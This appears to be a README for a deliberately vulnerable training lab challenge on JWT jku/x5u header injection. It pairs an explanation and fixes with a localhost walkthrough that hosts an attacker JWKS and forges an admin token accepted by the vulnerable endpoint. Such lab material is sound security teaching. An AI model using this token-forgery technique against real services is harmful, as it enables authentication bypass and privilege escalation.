# Challenge 05: jku/x5u header injection

- Category: JWT
- Vulnerable endpoint: `POST /challenges/jku-header-injection/vault`
- Difficulty: intermediate

## What is wrong

The vulnerable verifier fetches signing keys from the URL named in the
token's `jku` (or `x5u`) header. An attacker hosts their own JWKS document,
points the header at it, and signs tokens with a key the server itself
downloads. The server's trust decision is outsourced to the attacker.

## Attack walkthrough (local lab only)

Start the lab:

```bash
uvicorn app:app --port 8000
```

Play the attacker's web server on another localhost port:

```bash
mkdir -p /tmp/attacker-site
cat > /tmp/attacker-site/jwks.json <<'JSON'
{"keys":[{"kty":"oct","alg":"HS256","kid":"attacker-key-1","k":"YXR0YWNrZXItamt1LXNpZ25pbmcta2V5"}]}
JSON
(cd /tmp/attacker-site && python3 -m http.server 9090)
```

The `k` value above is base64url of `attacker-jku-signing-key`. Forge a
token that names that key and points `jku` at the attacker's JWKS:

```bash
FORGED=$(python3 scripts/forge_token.py --secret attacker-jku-signing-key \
  --header '{"alg":"HS256","typ":"JWT","kid":"attacker-key-1","jku":"http://127.0.0.1:9090/jwks.json"}' \
  --claim sub=admin --claim role=admin --exp-offset 600)
curl -s -X POST http://127.0.0.1:8000/challenges/jku-header-injection/vault \
  -H "Authorization: Bearer $FORGED"
```

Expected result (vulnerable mode): HTTP 200. The server fetched the attacker
JWKS and verified the token against the attacker's key.

## Secure mode

Restart with `PIAP_SECURE_MODE=1` and repeat. The endpoint returns HTTP 401
without fetching anything: key material never comes from token-controlled
URLs. Both `jku` and `x5u` headers cause immediate rejection.

## Fix

- Never fetch key material from URLs inside the token.
- Pin verification keys to configuration, or fetch them only from a
  configured issuer domain with TLS certificate validation and pinning.
- If remote JWKS is required, restrict it to the exact issuer origin and
  cache it with strict size and rate limits.

## Code pointers

- Vulnerable fetch: `app/challenges/jku_header_injection.py` (`vault`, `_fetch_jwks`).
- Secure rejection: same function, `lab.secure_mode` branch.

## References

- RFC 7515, section 4.1.2 (jku header) and RFC 7517 (JWK, x5u).
- PortSwigger Web Security Academy: JWT attacks.
